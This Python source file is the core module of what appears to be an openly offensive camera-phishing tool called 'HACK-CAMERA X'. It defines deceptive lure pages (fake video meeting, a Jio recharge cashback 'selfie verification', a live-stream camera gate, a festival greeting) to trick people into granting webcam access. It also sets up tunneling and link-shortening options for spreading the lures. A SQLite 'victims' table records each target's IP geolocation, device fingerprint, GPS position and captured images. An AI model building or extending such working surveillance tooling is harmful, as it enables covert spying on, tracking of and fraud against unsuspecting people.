# -*- coding: utf-8 -*-
"""HACK-CAMERA X — core module.

Configuration, SQLite persistence, user-agent intelligence and the
multi-provider IP geolocation resolver. Standard library only.
"""

import ipaddress
import json
import queue
import re
import sqlite3
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parent
DATA_DIR = ROOT / "data"
CAPTURES_DIR = DATA_DIR / "captures"
TEMPLATES_DIR = ROOT / "templates"
STATIC_DIR = ROOT / "static"
TOOLS_DIR = ROOT / "tools"

VERSION = "3.0"
APP_NAME = "HACK-CAMERA X"

# --------------------------------------------------------------------------
# Templates (lure profiles)
# --------------------------------------------------------------------------
TEMPLATES = {
    "meeting": {
        "label": "Online Meeting",
        "desc": "Video-conferencing pre-join screen (natural camera prompt)",
        "file": "meeting.html",
    },
    "jio": {
        "label": "Jio Recharge",
        "desc": "Mobile recharge page with selfie-verification cashback lure",
        "file": "jio.html",
    },
    "live": {
        "label": "Live Stream",
        "desc": "Live video page with human-verification camera gate",
        "file": "live.html",
    },
    "festival": {
        "label": "Festival Wish",
        "desc": "Greeting card that records a video wish back",
        "file": "festival.html",
    },
}
TEMPLATE_ORDER = ["meeting", "jio", "live", "festival"]

# --------------------------------------------------------------------------
# Configuration
# --------------------------------------------------------------------------
DEFAULT_CONFIG = {
    "template": "meeting",
    "festival": "Diwali",
    "stream_title": "Exclusive Live Event",
    "port": 7777,
    "burst": 6,
    "interval": 3,
    "gps": False,
    "tunnel": "none",              # none | cloudflared | ngrok
    "public_url": "",              # manual public URL override (own tunnel / VPS)
    "sound": True,
    "map_engine": "google-tiles",  # google-tiles | google-js | osm
    "google_api_key": "",
    "cloudflared_path": "",
    "ngrok_path": "",
    "shortener": "isgd",           # isgd | tinyurl | none
    "poll_ms": 1500,
}

CONFIG_KEYS = tuple(DEFAULT_CONFIG.keys())


class Config:
    """JSON-backed operator configuration with validation."""

    def __init__(self, path):
        self.path = Path(path)
        self.lock = threading.RLock()
        self.data = dict(DEFAULT_CONFIG)
        self.load()

    def load(self):
        try:
            raw = json.loads(self.path.read_text(encoding="utf-8"))
            if isinstance(raw, dict):
                self.data.update(self.validate(raw, partial=True))
        except Exception:
            pass
        return self.data

    def save(self):
        with self.lock:
            tmp = self.path.with_suffix(".tmp")
            tmp.write_text(json.dumps(self.data, indent=2), encoding="utf-8")
            tmp.replace(self.path)

    def get(self, key, default=None):
        with self.lock:
            return self.data.get(key, default)

    def all(self):
        with self.lock:
            return dict(self.data)

    @staticmethod
    def validate(patch, partial=False):
        """Return a sanitized copy containing only valid, whitelisted values."""
        out = {}
        if not isinstance(patch, dict):
            return out

        def _s(key, limit=300):
            if key in patch and isinstance(patch[key], (str, int, float)):
                return str(patch[key]).strip()[:limit]

        def _b(key):
            if key in patch:
                return bool(patch[key])

        def _i(key, lo, hi, default=None):
            if key in patch:
                try:
                    return max(lo, min(hi, int(float(patch[key]))))
                except Exception:
                    return default

        def _f(key, lo, hi, default=None):
            if key in patch:
                try:
                    return max(lo, min(hi, float(patch[key])))
                except Exception:
                    return default

        if "template" in patch and patch["template"] in TEMPLATES:
            out["template"] = patch["template"]
        v = _s("festival", 40)
        if v is not None:
            out["festival"] = v or "Diwali"
        v = _s("stream_title", 80)
        if v is not None:
            out["stream_title"] = v or "Exclusive Live Event"
        v = _i("port", 1024, 65535)
        if v is not None:
            out["port"] = v
        v = _i("burst", 1, 40)
        if v is not None:
            out["burst"] = v
        v = _f("interval", 1, 60)
        if v is not None:
            out["interval"] = v
        v = _i("poll_ms", 700, 10000)
        if v is not None:
            out["poll_ms"] = v
        for k in ("gps", "sound"):
            v = _b(k)
            if v is not None:
                out[k] = v
        if "tunnel" in patch and patch["tunnel"] in ("none", "cloudflared", "ngrok"):
            out["tunnel"] = patch["tunnel"]
        if "public_url" in patch:
            url = str(patch["public_url"] or "").strip().rstrip("/")[:300]
            if url and not re.match(r"^https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]+$", url):
                url = ""
            out["public_url"] = url
        if "map_engine" in patch and patch["map_engine"] in ("google-tiles", "google-js", "osm"):
            out["map_engine"] = patch["map_engine"]
        if "google_api_key" in patch:
            out["google_api_key"] = re.sub(r"[^A-Za-z0-9_\-]", "", str(patch["google_api_key"] or ""))[:120]
        for k in ("cloudflared_path", "ngrok_path"):
            if k in patch:
                out[k] = str(patch[k] or "").strip()[:260]
        if "shortener" in patch and patch["shortener"] in ("isgd", "tinyurl", "none"):
            out["shortener"] = patch["shortener"]

        if not partial:
            merged = dict(DEFAULT_CONFIG)
            merged.update(out)
            return merged
        return out


# --------------------------------------------------------------------------
# Country -> currency table (offline fallback for providers without currency)
# --------------------------------------------------------------------------
COUNTRY_CURRENCY = {
    "IN": ("INR", "Indian Rupee"), "US": ("USD", "US Dollar"), "GB": ("GBP", "British Pound"),
    "CA": ("CAD", "Canadian Dollar"), "AU": ("AUD", "Australian Dollar"), "NZ": ("NZD", "New Zealand Dollar"),
    "DE": ("EUR", "Euro"), "FR": ("EUR", "Euro"), "IT": ("EUR", "Euro"), "ES": ("EUR", "Euro"),
    "NL": ("EUR", "Euro"), "BE": ("EUR", "Euro"), "AT": ("EUR", "Euro"), "IE": ("EUR", "Euro"),
    "PT": ("EUR", "Euro"), "FI": ("EUR", "Euro"), "GR": ("EUR", "Euro"), "SK": ("EUR", "Euro"),
    "SI": ("EUR", "Euro"), "LT": ("EUR", "Euro"), "LV": ("EUR", "Euro"), "EE": ("EUR", "Euro"),
    "LU": ("EUR", "Euro"), "CY": ("EUR", "Euro"), "MT": ("EUR", "Euro"), "HR": ("EUR", "Euro"),
    "CH": ("CHF", "Swiss Franc"), "SE": ("SEK", "Swedish Krona"), "NO": ("NOK", "Norwegian Krone"),
    "DK": ("DKK", "Danish Krone"), "PL": ("PLN", "Polish Zloty"), "CZ": ("CZK", "Czech Koruna"),
    "HU": ("HUF", "Hungarian Forint"), "RO": ("RON", "Romanian Leu"), "BG": ("BGN", "Bulgarian Lev"),
    "RU": ("RUB", "Russian Ruble"), "UA": ("UAH", "Ukrainian Hryvnia"), "TR": ("TRY", "Turkish Lira"),
    "IL": ("ILS", "Israeli New Shekel"), "SA": ("SAR", "Saudi Riyal"), "AE": ("AED", "UAE Dirham"),
    "QA": ("QAR", "Qatari Riyal"), "KW": ("KWD", "Kuwaiti Dinar"), "BH": ("BHD", "Bahraini Dinar"),
    "OM": ("OMR", "Omani Rial"), "JO": ("JOD", "Jordanian Dinar"), "LB": ("LBP", "Lebanese Pound"),
    "EG": ("EGP", "Egyptian Pound"), "ZA": ("ZAR", "South African Rand"), "NG": ("NGN", "Nigerian Naira"),
    "KE": ("KES", "Kenyan Shilling"), "GH": ("GHS", "Ghanaian Cedi"), "ET": ("ETB", "Ethiopian Birr"),
    "TZ": ("TZS", "Tanzanian Shilling"), "UG": ("UGX", "Ugandan Shilling"), "MA": ("MAD", "Moroccan Dirham"),
    "DZ": ("DZD", "Algerian Dinar"), "TN": ("TND", "Tunisian Dinar"), "PK": ("PKR", "Pakistani Rupee"),
    "BD": ("BDT", "Bangladeshi Taka"), "LK": ("LKR", "Sri Lankan Rupee"), "NP": ("NPR", "Nepalese Rupee"),
    "BT": ("BTN", "Bhutanese Ngultrum"), "MV": ("MVR", "Maldivian Rufiyaa"), "AF": ("AFN", "Afghan Afghani"),
    "MM": ("MMK", "Burmese Kyat"), "TH": ("THB", "Thai Baht"), "VN": ("VND", "Vietnamese Dong"),
    "ID": ("IDR", "Indonesian Rupiah"), "MY": ("MYR", "Malaysian Ringgit"), "SG": ("SGD", "Singapore Dollar"),
    "PH": ("PHP", "Philippine Peso"), "HK": ("HKD", "Hong Kong Dollar"), "TW": ("TWD", "New Taiwan Dollar"),
    "JP": ("JPY", "Japanese Yen"), "KR": ("KRW", "South Korean Won"), "CN": ("CNY", "Chinese Yuan"),
    "MN": ("MNT", "Mongolian Tugrik"), "KZ": ("KZT", "Kazakhstani Tenge"), "UZ": ("UZS", "Uzbekistani Som"),
    "AZ": ("AZN", "Azerbaijani Manat"), "GE": ("GEL", "Georgian Lari"), "AM": ("AMD", "Armenian Dram"),
    "IQ": ("IQD", "Iraqi Dinar"), "IR": ("IRR", "Iranian Rial"), "SY": ("SYP", "Syrian Pound"),
    "BR": ("BRL", "Brazilian Real"), "AR": ("ARS", "Argentine Peso"), "CL": ("CLP", "Chilean Peso"),
    "CO": ("COP", "Colombian Peso"), "PE": ("PEN", "Peruvian Sol"), "VE": ("VES", "Venezuelan Bolivar"),
    "MX": ("MXN", "Mexican Peso"), "EC": ("USD", "US Dollar"), "BO": ("BOB", "Bolivian Boliviano"),
    "PY": ("PYG", "Paraguayan Guarani"), "UY": ("UYU", "Uruguayan Peso"), "CR": ("CRC", "Costa Rican Colon"),
    "PA": ("PAB", "Panamanian Balboa"), "GT": ("GTQ", "Guatemalan Quetzal"), "HN": ("HNL", "Honduran Lempira"),
    "SV": ("USD", "US Dollar"), "NI": ("NIO", "Nicaraguan Cordoba"), "DO": ("DOP", "Dominican Peso"),
    "CU": ("CUP", "Cuban Peso"), "JM": ("JMD", "Jamaican Dollar"), "TT": ("TTD", "Trinidad and Tobago Dollar"),
    "BS": ("BSD", "Bahamian Dollar"), "HT": ("HTG", "Haitian Gourde"), "IS": ("ISK", "Icelandic Krona"),
    "RS": ("RSD", "Serbian Dinar"), "BA": ("BAM", "Bosnia-Herzegovina Convertible Mark"),
    "MK": ("MKD", "Macedonian Denar"), "AL": ("ALL", "Albanian Lek"), "MD": ("MDL", "Moldovan Leu"),
    "BY": ("BYN", "Belarusian Ruble"), "FJ": ("FJD", "Fijian Dollar"), "PG": ("PGK", "Papua New Guinean Kina"),
    "KH": ("KHR", "Cambodian Riel"), "LA": ("LAK", "Lao Kip"), "BN": ("BND", "Brunei Dollar"),
    "TL": ("USD", "US Dollar"), "MO": ("MOP", "Macanese Pataca"),
}


# --------------------------------------------------------------------------
# IP helpers
# --------------------------------------------------------------------------
def normalize_ip(ip):
    """Normalize an IP string (strip port/zone/ipv4-mapped prefix). None if invalid."""
    if not ip:
        return None
    ip = str(ip).strip()
    if ip.startswith("["):  # [v6]:port
        ip = ip[1:].split("]", 1)[0]
    if ip.count(".") == 3 and ip.count(":") == 1:  # v4:port
        ip = ip.split(":", 1)[0]
    if "%" in ip:  # v6 zone index
        ip = ip.split("%", 1)[0]
    if ip.lower().startswith("::ffff:") and "." in ip:
        ip = ip[7:]
    try:
        return str(ipaddress.ip_address(ip))
    except ValueError:
        return None


def ip_kind(ip):
    """Return 'IPv4' | 'IPv6' | '' for an IP string."""
    try:
        a = ipaddress.ip_address(ip)
        return "IPv4" if a.version == 4 else "IPv6"
    except ValueError:
        return ""


def is_public_ip(ip):
    try:
        a = ipaddress.ip_address(ip)
    except ValueError:
        return False
    return not (a.is_private or a.is_loopback or a.is_link_local or a.is_reserved
                or a.is_multicast or a.is_unspecified)


def flag_emoji(country_code):
    cc = (country_code or "").strip().upper()
    if len(cc) != 2 or not cc.isalpha():
        return ""
    return "".join(chr(0x1F1E6 + ord(ch) - 65) for ch in cc)


def private_label(ip):
    """Human label for non-routable addresses (never geolocated externally)."""
    try:
        a = ipaddress.ip_address(ip)
    except ValueError:
        return "Unknown"
    if a.is_loopback:
        return "Loopback (local test)"
    if a.is_private:
        return "Private network (LAN)"
    if a.is_link_local:
        return "Link-local"
    return "Non-routable"


# --------------------------------------------------------------------------
# User-Agent intelligence
# --------------------------------------------------------------------------
_WIN_MAP = {
    "10.0": "Windows 10/11", "6.3": "Windows 8.1", "6.2": "Windows 8",
    "6.1": "Windows 7", "6.0": "Windows Vista", "5.1": "Windows XP",
}


def parse_ua(ua):
    """Parse a User-Agent into {os, os_version, browser, browser_version, device}."""
    ua = ua or ""
    out = {"os": "Unknown OS", "os_version": "", "browser": "Unknown Browser",
           "browser_version": "", "device": "Unknown"}
    low = ua.lower()

    # --- OS ---
    if "windows phone" in low:
        out["os"] = "Windows Phone"
    elif "iphone" in low or "ipod" in low:
        m = re.search(r"(?:iPhone|iPod) OS (\d+(?:[._]\d+)*)", ua)
        out["os"] = "iOS"
        out["os_version"] = m.group(1).replace("_", ".") if m else ""
        out["device"] = "Mobile"
    elif "ipad" in low:
        m = re.search(r"OS (\d+(?:[._]\d+)*)", ua)
        out["os"] = "iPadOS"
        out["os_version"] = m.group(1).replace("_", ".") if m else ""
        out["device"] = "Tablet"
    elif "android" in low:
        m = re.search(r"Android (\d+(?:\.\d+)*)", ua)
        out["os"] = "Android"
        out["os_version"] = m.group(1) if m else ""
        out["device"] = "Tablet" if ("mobile" not in low and "mobi" not in low) else "Mobile"
    elif "cros" in low:
        out["os"] = "ChromeOS"
        out["device"] = "Laptop"
    elif "mac os x" in low or "macintosh" in low:
        m = re.search(r"Mac OS X (\d+(?:[._]\d+)*)", ua)
        out["os"] = "macOS"
        out["os_version"] = m.group(1).replace("_", ".") if m else ""
        out["device"] = "Desktop"
    elif "windows nt" in low:
        m = re.search(r"Windows NT (\d+\.\d+)", ua)
        out["os"] = _WIN_MAP.get(m.group(1), "Windows") if m else "Windows"
        out["os_version"] = m.group(1) if m else ""
        out["device"] = "Desktop"
    elif "linux" in low:
        out["os"] = "Linux"
        m = re.search(r"Linux (x86_64|aarch64|i686|armv\w+)", ua)
        out["os_version"] = m.group(1) if m else ""
        out["device"] = "Desktop"

    # --- Browser (order matters) ---
    checks = [
        (r"Edg(?:e|A|iOS)?/(\d+(?:\.\d+)*)", "Edge"),
        (r"OPR/(\d+(?:\.\d+)*)", "Opera"),
        (r"SamsungBrowser/(\d+(?:\.\d+)*)", "Samsung Internet"),
        (r"Firefox/(\d+(?:\.\d+)*)", "Firefox"),
        (r"FxiOS/(\d+(?:\.\d+)*)", "Firefox iOS"),
        (r"CriOS/(\d+(?:\.\d+)*)", "Chrome iOS"),
        (r"HeadlessChrome/(\d+(?:\.\d+)*)", "HeadlessChrome"),
        (r"Chrome/(\d+(?:\.\d+)*)", "Chrome"),
        (r"Version/(\d+(?:\.\d+)*).*Safari/", "Safari"),
        (r"MSIE (\d+(?:\.\d+)*)", "Internet Explorer"),
        (r"Trident/.*rv:(\d+(?:\.\d+)*)", "Internet Explorer"),
    ]
    for pattern, name in checks:
        m = re.search(pattern, ua)
        if m:
            out["browser"] = name
            out["browser_version"] = m.group(1).split(".")[0]
            break
    if out["browser"] == "Unknown Browser":
        for token, name in (("curl/", "curl"), ("wget/", "wget"), ("python-requests", "python-requests"),
                            ("python-urllib", "python-urllib"), ("okhttp", "OkHttp"),
                            ("go-http-client", "Go HTTP"), ("bot", "Bot")):
            if token in low:
                out["browser"] = name
                break
    if out["browser"] in ("curl", "wget", "python-requests", "python-urllib", "Go HTTP", "Bot", "HeadlessChrome"):
        out["device"] = "Bot"
    if out["device"] == "Unknown":
        out["device"] = "Desktop" if out["os"] not in ("Unknown OS",) else "Unknown"
    return out


# --------------------------------------------------------------------------
# Geolocation
# --------------------------------------------------------------------------
def _http_json(url, timeout=6):
    req = urllib.request.Request(url, headers={
        "User-Agent": "HCX-C2/3.0", "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read(65536)
    return json.loads(raw.decode("utf-8", "replace"))


def _finish_geo(g):
    """Fill derived fields (flag, currency) on a normalized geo dict."""
    cc = (g.get("country_code") or "").upper()
    if cc:
        if not g.get("flag"):
            g["flag"] = flag_emoji(cc)
        cur = COUNTRY_CURRENCY.get(cc)
        if cur:
            g.setdefault("currency_code", cur[0])
            g.setdefault("currency", cur[1])
    for k in ("country", "region", "city", "isp", "org", "asn", "domain", "timezone",
              "tz_abbr", "utc_offset", "currency", "currency_code", "continent",
              "country_code", "postal", "calling_code", "flag", "provider"):
        if g.get(k) is None:
            g[k] = ""
    return g


def _geo_ipwhois(ip):
    data = _http_json("https://ipwho.is/%s" % ip)
    if not data.get("success"):
        return None
    conn = data.get("connection") or {}
    tz = data.get("timezone") or {}
    flag = data.get("flag") or {}
    asn = conn.get("asn")
    return _finish_geo({
        "ip": data.get("ip") or ip,
        "ip_type": data.get("type") or ip_kind(ip),
        "continent": data.get("continent") or "",
        "country": data.get("country") or "",
        "country_code": data.get("country_code") or "",
        "region": data.get("region") or "",
        "city": data.get("city") or "",
        "postal": data.get("postal") or "",
        "lat": data.get("latitude"),
        "lon": data.get("longitude"),
        "isp": conn.get("isp") or "",
        "org": conn.get("org") or "",
        "asn": ("AS%s" % asn) if asn else "",
        "domain": conn.get("domain") or "",
        "timezone": tz.get("id") or "",
        "tz_abbr": tz.get("abbr") or "",
        "utc_offset": tz.get("utc") or "",
        "calling_code": ("+" + str(data.get("calling_code"))) if data.get("calling_code") else "",
        "flag": flag.get("emoji") or "",
        "provider": "ipwho.is",
    })


def _geo_ipinfo(ip):
    data = _http_json("https://ipinfo.io/%s/json" % ip)
    if data.get("bogon") or not data.get("loc"):
        if not data.get("country"):
            return None
    lat = lon = None
    loc = data.get("loc") or ""
    if "," in loc:
        try:
            lat, lon = [float(x) for x in loc.split(",", 1)]
        except ValueError:
            lat = lon = None
    org = data.get("org") or ""
    asn = ""
    m = re.match(r"(AS\d+)\s*(.*)", org)
    if m:
        asn = m.group(1)
    return _finish_geo({
        "ip": data.get("ip") or ip,
        "ip_type": ip_kind(ip),
        "country": data.get("country") or "",
        "country_code": data.get("country") or "",
        "region": data.get("region") or "",
        "city": data.get("city") or "",
        "postal": data.get("postal") or "",
        "lat": lat,
        "lon": lon,
        "org": m.group(2) if m else org,
        "isp": m.group(2) if m else org,
        "asn": asn,
        "timezone": data.get("timezone") or "",
        "provider": "ipinfo.io",
    })


def _geo_ipapi(ip):
    url = ("http://ip-api.com/json/%s?fields=status,message,country,countryCode,regionName,"
           "city,lat,lon,isp,org,as,timezone,currency,zip" % ip)
    data = _http_json(url, timeout=4)
    if data.get("status") != "success":
        return None
    return _finish_geo({
        "ip": ip,
        "ip_type": ip_kind(ip),
        "country": data.get("country") or "",
        "country_code": data.get("countryCode") or "",
        "region": data.get("regionName") or "",
        "city": data.get("city") or "",
        "postal": data.get("zip") or "",
        "lat": data.get("lat"),
        "lon": data.get("lon"),
        "isp": data.get("isp") or "",
        "org": data.get("org") or "",
        "asn": (data.get("as") or "").split(" ")[0],
        "timezone": data.get("timezone") or "",
        "currency": data.get("currency") or "",
        "provider": "ip-api.com",
    })


def lookup_ip(ip):
    """Resolve geolocation for a public IP via the provider chain. None on failure."""
    ip = normalize_ip(ip)
    if not ip or not is_public_ip(ip):
        return None
    for fn in (_geo_ipwhois, _geo_ipinfo, _geo_ipapi):
        try:
            data = fn(ip)
            if data and data.get("lat") is not None and data.get("lon") is not None:
                return data
        except Exception:
            continue
    return None


def lookup_self():
    """Resolve the operator workstation's public egress IP + geolocation."""
    try:
        data = _http_json("https://ipwho.is/", timeout=6)
        if data.get("success"):
            conn = data.get("connection") or {}
            tz = data.get("timezone") or {}
            flag = data.get("flag") or {}
            asn = conn.get("asn")
            return _finish_geo({
                "ip": data.get("ip") or "",
                "ip_type": data.get("type") or "",
                "continent": data.get("continent") or "",
                "country": data.get("country") or "",
                "country_code": data.get("country_code") or "",
                "region": data.get("region") or "",
                "city": data.get("city") or "",
                "postal": data.get("postal") or "",
                "lat": data.get("latitude"),
                "lon": data.get("longitude"),
                "isp": conn.get("isp") or "",
                "org": conn.get("org") or "",
                "asn": ("AS%s" % asn) if asn else "",
                "domain": conn.get("domain") or "",
                "timezone": tz.get("id") or "",
                "tz_abbr": tz.get("abbr") or "",
                "utc_offset": tz.get("utc") or "",
                "calling_code": ("+" + str(data.get("calling_code"))) if data.get("calling_code") else "",
                "flag": flag.get("emoji") or "",
                "provider": "ipwho.is",
            })
    except Exception:
        pass
    try:
        data = _http_json("https://ipinfo.io/json", timeout=6)
        loc = (data.get("loc") or "").split(",")
        lat = float(loc[0]) if len(loc) == 2 else None
        lon = float(loc[1]) if len(loc) == 2 else None
        return _finish_geo({
            "ip": data.get("ip") or "", "ip_type": "",
            "country": data.get("country") or "", "country_code": data.get("country") or "",
            "region": data.get("region") or "", "city": data.get("city") or "",
            "postal": data.get("postal") or "",
            "lat": lat, "lon": lon, "org": data.get("org") or "",
            "isp": data.get("org") or "", "timezone": data.get("timezone") or "",
            "provider": "ipinfo.io",
        })
    except Exception:
        return None


class GeoResolver:
    """Background, rate-paced IP geolocation queue with on-disk cache."""

    CACHE_TTL = 86400

    def __init__(self, store, on_result):
        self.store = store
        self.on_result = on_result  # callback(ip, geo_dict_or_None, source)
        self._q = queue.Queue()
        self._pending = set()
        self._lock = threading.Lock()
        threading.Thread(target=self._worker, name="geo-resolver", daemon=True).start()

    def submit(self, ip, force=False):
        ip = normalize_ip(ip)
        if not ip or not is_public_ip(ip):
            return False
        if not force:
            cached = self.store.geo_cache_get(ip, self.CACHE_TTL)
            if cached:
                try:
                    self.on_result(ip, cached, "cache")
                except Exception:
                    pass
                return True
        with self._lock:
            if ip in self._pending:
                return False
            self._pending.add(ip)
        self._q.put(ip)
        return True

    def _worker(self):
        while True:
            ip = self._q.get()
            try:
                geo = lookup_ip(ip)
                if geo:
                    self.store.geo_cache_put(ip, geo.get("provider", ""), geo)
                    self.on_result(ip, geo, geo.get("provider", ""))
                else:
                    self.on_result(ip, None, "")
            except Exception:
                pass
            finally:
                with self._lock:
                    self._pending.discard(ip)
                time.sleep(0.7)  # pace free-tier providers


# --------------------------------------------------------------------------
# SQLite store
# --------------------------------------------------------------------------
SCHEMA = """
CREATE TABLE IF NOT EXISTS victims (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  code TEXT DEFAULT '', sid TEXT UNIQUE, callsign TEXT DEFAULT '', note TEXT DEFAULT '',
  origin INTEGER DEFAULT 0,
  first_seen REAL, last_seen REAL,
  ip TEXT DEFAULT '', ip_type TEXT DEFAULT '', ip_source TEXT DEFAULT '',
  country TEXT DEFAULT '', country_code TEXT DEFAULT '', region TEXT DEFAULT '', city TEXT DEFAULT '',
  postal TEXT DEFAULT '', continent TEXT DEFAULT '', lat REAL, lon REAL,
  geo_source TEXT DEFAULT '', geo_ts REAL,
  isp TEXT DEFAULT '', org TEXT DEFAULT '', asn TEXT DEFAULT '', domain TEXT DEFAULT '',
  tz_ip TEXT DEFAULT '', tz_abbr TEXT DEFAULT '', utc_offset TEXT DEFAULT '',
  currency TEXT DEFAULT '', currency_code TEXT DEFAULT '', calling_code TEXT DEFAULT '',
  os TEXT DEFAULT '', os_version TEXT DEFAULT '', browser TEXT DEFAULT '', browser_version TEXT DEFAULT '',
  device TEXT DEFAULT '',
  screen TEXT DEFAULT '', lang TEXT DEFAULT '', langs TEXT DEFAULT '', tz_client TEXT DEFAULT '',
  tzoff INTEGER DEFAULT 0, platform TEXT DEFAULT '', cores INTEGER DEFAULT 0, memory REAL DEFAULT 0,
  gpu TEXT DEFAULT '', battery TEXT DEFAULT '', touch INTEGER DEFAULT 0, conn TEXT DEFAULT '',
  dnt INTEGER DEFAULT 0,
  gps_lat REAL, gps_lon REAL, gps_acc REAL,
  ua TEXT DEFAULT '', referer TEXT DEFAULT '', accept_lang TEXT DEFAULT '',
  beacons INTEGER DEFAULT 0, captures INTEGER DEFAULT 0,
  last_kind TEXT DEFAULT ''
);
CREATE TABLE IF NOT EXISTS events (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  ts REAL, victim_id INTEGER, code TEXT DEFAULT '',
  level TEXT DEFAULT 'info', kind TEXT DEFAULT '', message TEXT DEFAULT ''
);
CREATE TABLE IF NOT EXISTS captures (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  ts REAL, victim_id INTEGER, code TEXT DEFAULT '', kind TEXT DEFAULT 'webcam',
  file TEXT DEFAULT '', size INTEGER DEFAULT 0, w INTEGER DEFAULT 0, h INTEGER DEFAULT 0
);
CREATE TABLE IF NOT EXISTS geo_cache (ip TEXT PRIMARY KEY, ts REAL, provider TEXT, data TEXT);
CREATE INDEX IF NOT EXISTS idx_victims_ip ON victims(ip);
"""

# Columns that may be set through update_victim()
_VICTIM_COLUMNS = {
    "code", "sid", "callsign", "note", "origin", "first_seen", "last_seen",
    "ip", "ip_type", "ip_source", "country", "country_code", "region", "city",
    "postal", "continent", "lat", "lon", "geo_source", "geo_ts", "isp", "org",
    "asn", "domain", "tz_ip", "tz_abbr", "utc_offset", "currency", "currency_code",
    "calling_code", "os", "os_version", "browser", "browser_version", "device",
    "screen", "lang", "langs", "tz_client", "tzoff", "platform", "cores", "memory",
    "gpu", "battery", "touch", "conn", "dnt", "gps_lat", "gps_lon", "gps_acc",
    "ua", "referer", "accept_lang", "beacons", "captures", "last_kind",
}


def to_base36(n):
    chars = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    if n <= 0:
        return "0"
    out = ""
    while n:
        n, r = divmod(n, 36)
        out = chars[r] + out
    return out


class Store:
    """Thread-safe SQLite persistence for victims, events and captures."""

    def __init__(self, db_path):
        self.db_path = Path(db_path)
        self.db_path.parent.mkdir(parents=True, exist_ok=True)
        self.lock = threading.RLock()
        self.conn = sqlite3.connect(str(self.db_path), check_same_thread=False)
        self.conn.row_factory = sqlite3.Row
        with self.lock:
            self.conn.executescript(SCHEMA)
            self.conn.commit()

    def close(self):
        with self.lock:
            try:
                self.conn.close()
            except Exception:
                pass

    # ---- low level ----
    def _exec(self, sql, params=()):
        with self.lock:
            cur = self.conn.execute(sql, params)
            self.conn.commit()
            return cur

    def _rows(self, sql, params=()):
        with self.lock:
            return [dict(r) for r in self.conn.execute(sql, params).fetchall()]

    def _one(self, sql, params=()):
        with self.lock:
            r = self.conn.execute(sql, params).fetchone()
            return dict(r) if r else None

    # ---- events ----
    def event(self, kind, level, message, victim_id=None, code=""):
        return self._exec(
            "INSERT INTO events(ts, victim_id, code, level, kind, message) VALUES(?,?,?,?,?,?)",
            (time.time(), victim_id, code or "", level, kind, message[:400])).lastrowid

    def list_events(self, limit=80):
        rows = self._rows("SELECT * FROM events ORDER BY id DESC LIMIT ?", (limit,))
        rows.reverse()
        return rows

    # ---- victims ----
    def get_victim(self, vid):
        return self._one("SELECT * FROM victims WHERE id=?", (vid,))

    def get_victim_by_sid(self, sid):
        return self._one("SELECT * FROM victims WHERE sid=?", (sid,))

    def victims_by_ip(self, ip):
        return self._rows("SELECT * FROM victims WHERE ip=?", (ip,))

    def create_victim(self, sid, **fields):
        now = time.time()
        fields = {k: v for k, v in fields.items() if k in _VICTIM_COLUMNS}
        fields.setdefault("first_seen", now)
        fields["last_seen"] = fields.get("last_seen") or now
        fields["sid"] = sid
        cols = ", ".join(fields.keys())
        marks = ", ".join("?" for _ in fields)
        with self.lock:
            cur = self.conn.execute(
                "INSERT INTO victims(%s) VALUES(%s)" % (cols, marks), tuple(fields.values()))
            vid = cur.lastrowid
            code = "VX-" + to_base36(vid).zfill(3)
            self.conn.execute("UPDATE victims SET code=? WHERE id=?", (code, vid))
            self.conn.commit()
        return vid, code

    def update_victim(self, vid, **fields):
        fields = {k: v for k, v in fields.items() if k in _VICTIM_COLUMNS}
        if not fields:
            return
        sets = ", ".join("%s=?" % k for k in fields)
        self._exec("UPDATE victims SET %s WHERE id=?" % sets, tuple(fields.values()) + (vid,))

    def list_victims(self):
        return self._rows("SELECT * FROM victims ORDER BY last_seen DESC")

    # ---- captures ----
    def add_capture(self, victim_id, code, kind, rel_file, size, w=0, h=0):
        cid = self._exec(
            "INSERT INTO captures(ts, victim_id, code, kind, file, size, w, h) VALUES(?,?,?,?,?,?,?,?)",
            (time.time(), victim_id, code or "", kind, rel_file, size, w, h)).lastrowid
        self._exec("UPDATE victims SET captures = captures + 1 WHERE id=?", (victim_id,))
        return cid

    def list_captures(self, limit=120):
        return self._rows("SELECT * FROM captures ORDER BY id DESC LIMIT ?", (limit,))

    # ---- stats ----
    def stats(self):
        v = self._one("SELECT COUNT(*) AS n FROM victims") or {"n": 0}
        c = self._one("SELECT COUNT(*) AS n FROM captures") or {"n": 0}
        e = self._one("SELECT COUNT(*) AS n FROM events") or {"n": 0}
        now = time.time()
        live = self._one("SELECT COUNT(*) AS n FROM victims WHERE last_seen >= ?", (now - 90,)) or {"n": 0}
        return {"victims": v["n"], "captures": c["n"], "events": e["n"], "live": live["n"]}

    # ---- purge ----
    def purge_victim(self, vid):
        files = [r["file"] for r in self._rows("SELECT file FROM captures WHERE victim_id=?", (vid,))]
        with self.lock:
            self.conn.execute("DELETE FROM captures WHERE victim_id=?", (vid,))
            self.conn.execute("DELETE FROM events WHERE victim_id=?", (vid,))
            self.conn.execute("DELETE FROM victims WHERE id=?", (vid,))
            self.conn.commit()
        return files

    def purge_all(self):
        files = [r["file"] for r in self._rows("SELECT file FROM captures")]
        with self.lock:
            self.conn.execute("DELETE FROM captures")
            self.conn.execute("DELETE FROM events")
            self.conn.execute("DELETE FROM victims")
            self.conn.commit()
        return files

    # ---- geo cache ----
    def geo_cache_get(self, ip, max_age=86400):
        row = self._one("SELECT * FROM geo_cache WHERE ip=?", (ip,))
        if not row:
            return None
        if time.time() - (row.get("ts") or 0) > max_age:
            return None
        try:
            return json.loads(row["data"])
        except Exception:
            return None

    def geo_cache_put(self, ip, provider, data):
        self._exec(
            "INSERT INTO geo_cache(ip, ts, provider, data) VALUES(?,?,?,?) "
            "ON CONFLICT(ip) DO UPDATE SET ts=excluded.ts, provider=excluded.provider, data=excluded.data",
            (ip, time.time(), provider, json.dumps(data)))
